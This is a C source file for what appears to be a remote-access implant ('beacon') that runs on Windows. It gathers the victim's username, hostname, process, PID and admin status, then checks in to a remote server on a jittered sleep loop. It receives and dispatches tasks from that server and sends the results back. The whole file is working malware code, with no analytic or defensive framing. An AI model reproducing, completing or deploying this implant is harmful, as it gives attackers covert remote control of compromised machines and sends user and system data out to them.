#include <windows.h>
#include <stdlib.h>
#include <lmcons.h>
#include "beacon.h"
#include "transport.h"
#include "tasks.h"
#include "callback.h"

DECLSPEC_IMPORT BOOL WINAPI ADVAPI32$GetUserNameA( LPSTR, LPDWORD );
DECLSPEC_IMPORT BOOL WINAPI ADVAPI32$AllocateAndInitializeSid( PSID_IDENTIFIER_AUTHORITY, BYTE, DWORD, DWORD, DWORD, DWORD, DWORD, DWORD, DWORD, DWORD, PSID *);
DECLSPEC_IMPORT BOOL WINAPI ADVAPI32$CheckTokenMembership( HANDLE, PSID, PBOOL );
DECLSPEC_IMPORT PVOID WINAPI ADVAPI32$FreeSid( PSID );
DECLSPEC_IMPORT NTSTATUS WINAPI BCRYPT$BCryptGenRandom( BCRYPT_ALG_HANDLE, PUCHAR, ULONG, ULONG );
DECLSPEC_IMPORT HMODULE WINAPI KERNEL32$GetModuleHandleA(LPCSTR );
DECLSPEC_IMPORT BOOL WINAPI KERNEL32$GetComputerNameA( LPSTR, LPDWORD );
DECLSPEC_IMPORT DWORD WINAPI KERNEL32$GetModuleFileNameA( HMODULE, LPSTR, DWORD );
DECLSPEC_IMPORT DWORD WINAPI KERNEL32$GetCurrentProcessId( );
DECLSPEC_IMPORT HANDLE WINAPI KERNEL32$GetCurrentProcess( );
DECLSPEC_IMPORT BOOL WINAPI KERNEL32$IsWow64Process( HANDLE, PBOOL );
DECLSPEC_IMPORT ULONGLONG WINAPI KERNEL32$GetTickCount64( );
DECLSPEC_IMPORT VOID WINAPI KERNEL32$Sleep( DWORD );
DECLSPEC_IMPORT VOID WINAPI KERNEL32$ExitProcess( UINT );
DECLSPEC_IMPORT VOID WINAPI KERNEL32$ExitThread( DWORD );
DECLSPEC_IMPORT int WINAPIV MSVCRT$vsnprintf( char*, size_t, const char*, va_list );
DECLSPEC_IMPORT void* WINAPIV MSVCRT$malloc( size_t );
DECLSPEC_IMPORT void WINAPIV MSVCRT$free( void* );
DECLSPEC_IMPORT char* WINAPIV MSVCRT$strrchr( const char *, int );
DECLSPEC_IMPORT size_t WINAPIV MSVCRT$strlen( const char * );
DECLSPEC_IMPORT int WINAPIV MSVCRT$rand( void );
DECLSPEC_IMPORT void WINAPIV MSVCRT$srand( unsigned int );

#define memset(dst, src, len) __stosb(( u_char* )( dst ), src, len );
#define memcpy(dst, src, len) __movsb(( u_char* )( dst ), ( u_char* )( src ), len );

FARPROC __dispatch_task( DWORD id );

uint32_t __getSleep( );
uint8_t  __getJitter( );
uint8_t  __getExitFunc( );

uint32_t gCurrentTaskId = 0;

void go( )
{
    beacon_state_t state;
    memset( &state, 0, sizeof( beacon_state_t ));

    /* generate random session id */
    state.sessionId = randomUint( );

    /* set initial sleep & jitter values */
    state.sleep  = __getSleep( );
    state.jitter = __getJitter( );

    /* generate metadata */
    generateMetadata( &state );

    /* try and init transport */
    state.running = transportInit( );

    while ( state.running )
    {
        /* try and checkin */
        bool success = checkin( &state );

        /* check if we exited */
        if ( !state.running ) {
            break;
        }
        
        /* sleep */
        uint32_t delta = ( uint32_t )( state.sleep * ( state.jitter / 100.0 ));
        uint32_t max   = state.sleep + delta;
        uint32_t min   = state.sleep - delta;
        
        MSVCRT$srand( KERNEL32$GetTickCount64( ));
        uint32_t interval = ( uint32_t )( (( double )MSVCRT$rand( ) / RAND_MAX ) * ( max - min ) + min );
        KERNEL32$Sleep( interval ); 
        
        if ( !success )
        {
            /* try and reconnect */
            transportClose( );
            transportInit( );
        }
    }
    
    /* cleanup */
    transportClose( );

    if ( __getExitFunc( ) == 0 ) {
        KERNEL32$ExitProcess( 0 );
    } else {
        KERNEL32$ExitThread( 0 );
    }
}

bool isAdmin( )
{
    SID_IDENTIFIER_AUTHORITY ntAuth = SECURITY_NT_AUTHORITY;
    PSID sid;

    if ( !ADVAPI32$AllocateAndInitializeSid( &ntAuth, 2, SECURITY_BUILTIN_DOMAIN_RID, DOMAIN_ALIAS_RID_ADMINS, 0, 0, 0, 0, 0, 0, &sid )) {
        return FALSE;
    }

    BOOL isAdmin = FALSE;
    ADVAPI32$CheckTokenMembership( NULL, sid, &isAdmin );

    ADVAPI32$FreeSid( sid );
    return isAdmin;
}

void generateMetadata( beacon_state_t* state )
{
    /* create a buffer to hold all metadata fields */
    bufferp buffer;
    BufferAlloc( &buffer, METADATA_MAX_LEN );

    /* write the session id */
    BufferPutInt( &buffer, state->sessionId );

    /* username */
    char username[UNLEN];
    DWORD szUsername = sizeof(username);
    ADVAPI32$GetUserNameA( username, &szUsername );
    BufferPutString( &buffer, username, szUsername - 1 ); // strip off the null char

    /* hostname */
    char hostname[MAX_COMPUTERNAME_LENGTH + 1];
    DWORD szHostname = sizeof(hostname);
    KERNEL32$GetComputerNameA( hostname, &szHostname );
    BufferPutString( &buffer, hostname, szHostname );

    /* process */
    char modulePath[MAX_PATH];
    KERNEL32$GetModuleFileNameA( NULL, modulePath, MAX_PATH );
    char* process = MSVCRT$strrchr( modulePath, '\\' );
    process = process ? process + 1 : modulePath;
    int szProcess = MSVCRT$strlen( process );
    BufferPutString( &buffer, process, szProcess );

    /* pid */
    BufferPutInt( &buffer, KERNEL32$GetCurrentProcessId( ));

    /* flags */
    short flags = 0;

    if ( !IS_X64( ))
    {
        flags |= METADATA_FLAG_X86_SESSION;

        BOOL wow64;
        KERNEL32$IsWow64Process( KERNEL32$GetCurrentProcess( ), &wow64 );

        if ( !wow64 ) {
            flags |= METADATA_FLAG_X86_SYSTEM;
        }
    }

    if ( isAdmin( )) {
        flags |= METADATA_FLAG_ELEVATED;
    }

    BufferPutShort( &buffer, flags );

    /* initial sleep & jitter */
    BufferPutInt( &buffer, state->sleep );
    BufferPutShort( &buffer, state->jitter );

    /* copy buffer */
    memcpy( state->metadata, buffer.original, buffer.length );
    state->szMetadata = buffer.length;

    /* free buffer */
    BufferFree( &buffer );
}

bool checkin( beacon_state_t* state )
{
    /* pack metadata into a tlv */
    bufferp sendBuffer;
    BufferAlloc( &sendBuffer, state->szMetadata + 8 );
    BufferPutInt( &sendBuffer, TLV_METADATA );
    BufferPutInt( &sendBuffer, state->szMetadata );
    BufferPutPtr( &sendBuffer, ( char* )( state->metadata ), state->szMetadata );

    /* prep recv buffer */
    char* temp = MSVCRT$malloc( TASKS_MAX_RECV );

    /* send and recv */
    int received = transportGo( sendBuffer.original, sendBuffer.size, temp, TASKS_MAX_RECV );

    /* don't need send buf anymore */
    BufferFree( &sendBuffer );

    if ( received == -1 )
    {
        MSVCRT$free( temp );
        return false;
    }

    /* parse into bufferp */
    bufferp recvBuffer;
    BufferParse( &recvBuffer, temp, received );

    /* we need at least 8 bytes to read T & L */
    if ( received >= 8 ) {
        handleDownstreamData( state, &recvBuffer );
    }
    
    /* free recv buf*/
    BufferFree( &recvBuffer );
    return true;
}

void handleDownstreamData( beacon_state_t* state, bufferp* buffer )
{
    /** walk buffer and read TLV
     * most likely it will be TLV_TASK
     */

    while ( BufferRemaining( buffer ) > 0 )
    {
        uint32_t type = ( uint32_t )( BufferGetInt( buffer ));
        int      len  = BufferGetInt( buffer );
        char*    data = BufferGetPtr( buffer, len );

        /* handle based on T */
        switch ( type )
        {
            case TLV_TASK:
            {
                dispatchTask( state, data, len );
                break;
            }
                
            default: {
                break;
            }
        }
    }
}

void runTask( beacon_state_t* state, uint32_t cmdId, char* taskData, int szTaskData )
{
    if ( cmdId == CMD_EXIT )
    {
        state->running = false;
        beaconOutput( CALLBACK_EXIT, NULL, 0 );
    }
    else if ( cmdId == CMD_SLEEP )
    {
        bufferp buffer;
        BufferParse( &buffer, taskData, szTaskData );

        uint32_t sleep = ( uint32_t )( BufferGetInt( &buffer ));
        
        if ( sleep == 0 ) {
            sleep = 10;
        }

        state->sleep = sleep;

        if ( BufferRemaining( &buffer ) > 0 ) {
            state->jitter = ( uint8_t )( BufferGetShort( &buffer ));
        }

        beaconOutput( CALLBACK_SLEEP, NULL, 0 );
    }
    else
    {
        TASK_DISPATCHER dispatcher = ( TASK_DISPATCHER )( __dispatch_task( cmdId ));

        if ( !dispatcher ) {
            return;
        }

        dispatcher( taskData, szTaskData );
    }
}

void dispatchTask( beacon_state_t* state, char* taskData, int szTaskData )
{
    /* yet another buffer */
    bufferp buffer;
    BufferParse( &buffer, taskData, szTaskData );

    /* read task id */
    gCurrentTaskId = BufferGetInt( &buffer );

    /* read cmd id */
    uint32_t cmd = BufferGetInt( &buffer );

    /* read task data length */
    int len = BufferGetInt( &buffer );

    /* read data */
    char* ptr = BufferGetPtr( &buffer, len );

    /* run the task */
    runTask( state, cmd, ptr, len );
}

void beaconOutput( int type, char* data, int szData )
{
    /* create buffer */
    bufferp buffer;
    BufferAlloc( &buffer, szData + 24 );

    /* pack the data */
    BufferPutInt( &buffer, TLV_OUTPUT );
    BufferPutInt( &buffer, szData + 16 );     // total length of everything
    BufferPutInt( &buffer, gCurrentTaskId );  // current task id
    BufferPutInt( &buffer, type );            // callback type
    BufferPutInt( &buffer, TRUE );            // temp, completed
    BufferPutInt( &buffer, szData );          // output length

    if ( szData > 0 ) {
        BufferPutPtr( &buffer, data, szData );  // output
    }
    
    /* send it */
    transportGo( buffer.original, buffer.size, NULL, 0 );

    /* free buffer */
    BufferFree( &buffer );
}

void beaconPrintf( int type, char* fmt, ... )
{
    int     len;
    char*   temp;
    va_list args;
 
    va_start( args, fmt );
    len = MSVCRT$vsnprintf( NULL, 0, fmt, args );
    va_end( args );
 
    if ( len < 0 ) {
        return;
    }
 
    temp = MSVCRT$malloc( len + 1 );
 
    if ( temp == NULL ) {
        return;
    }
 
    va_start( args, fmt );
    MSVCRT$vsnprintf( temp, len + 1, fmt, args );
    va_end( args );
 
    beaconOutput( type, temp, len );
    MSVCRT$free( temp );
}

void randomBytes( u_char* buffer, size_t szBuffer ) {
    BCRYPT$BCryptGenRandom( NULL, buffer, szBuffer, BCRYPT_USE_SYSTEM_PREFERRED_RNG );
}

uint32_t randomUint( )
{
    uint32_t value;
    randomBytes( ( u_char* )( &value ), sizeof(uint32_t) );
    return value;
}
